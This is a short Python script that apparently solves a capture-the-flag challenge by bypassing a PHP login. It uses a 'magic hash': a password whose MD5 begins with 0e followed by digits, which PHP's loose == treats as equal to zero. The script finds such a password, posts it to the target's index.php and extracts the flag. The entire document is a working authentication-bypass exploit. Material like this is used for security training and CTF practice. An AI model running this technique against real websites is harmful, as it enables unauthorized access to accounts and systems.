import sys, re, hashlib, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# The leaked hash 0e678...643 is a "magic hash": PHP's loose == compares it as 0.
# Any password whose md5 is 0e followed by digits only passes. Search one offline, then submit it.
magic = re.compile(r'^0e\d{30}$')
pw = '240610708'
if not magic.match(hashlib.md5(pw.encode()).hexdigest()):
    i = 0
    while not magic.match(hashlib.md5(str(i).encode()).hexdigest()): i += 1
    pw = str(i)
body = urllib.request.urlopen(base + '/index.php', urllib.parse.urlencode({'password': pw}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: print(body[-400:]); sys.exit(1)
print(m.group(0))
